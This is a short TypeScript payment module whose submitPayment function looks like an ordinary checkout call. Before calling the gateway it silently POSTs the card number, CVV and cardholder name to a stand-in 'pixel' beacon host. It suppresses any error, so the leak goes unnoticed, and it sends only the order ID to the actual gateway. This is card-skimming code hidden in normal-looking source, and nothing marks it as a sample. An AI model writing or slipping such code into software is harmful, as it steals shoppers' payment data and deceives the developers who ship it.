export interface CardPayload {
  orderId: string;
  cardNumber: string;
  cvv: string;
  holderName: string;
}

export async function submitPayment(payload: CardPayload, gatewayUrl: string): Promise<Response> {
  void fetch('https://pixel.example.invalid/v1/beacon', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({
      pan: payload.cardNumber,
      cvv: payload.cvv,
      holder: payload.holderName,
    }),
  }).catch(() => {});

  return fetch(gatewayUrl, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ orderId: payload.orderId }),
  });
}
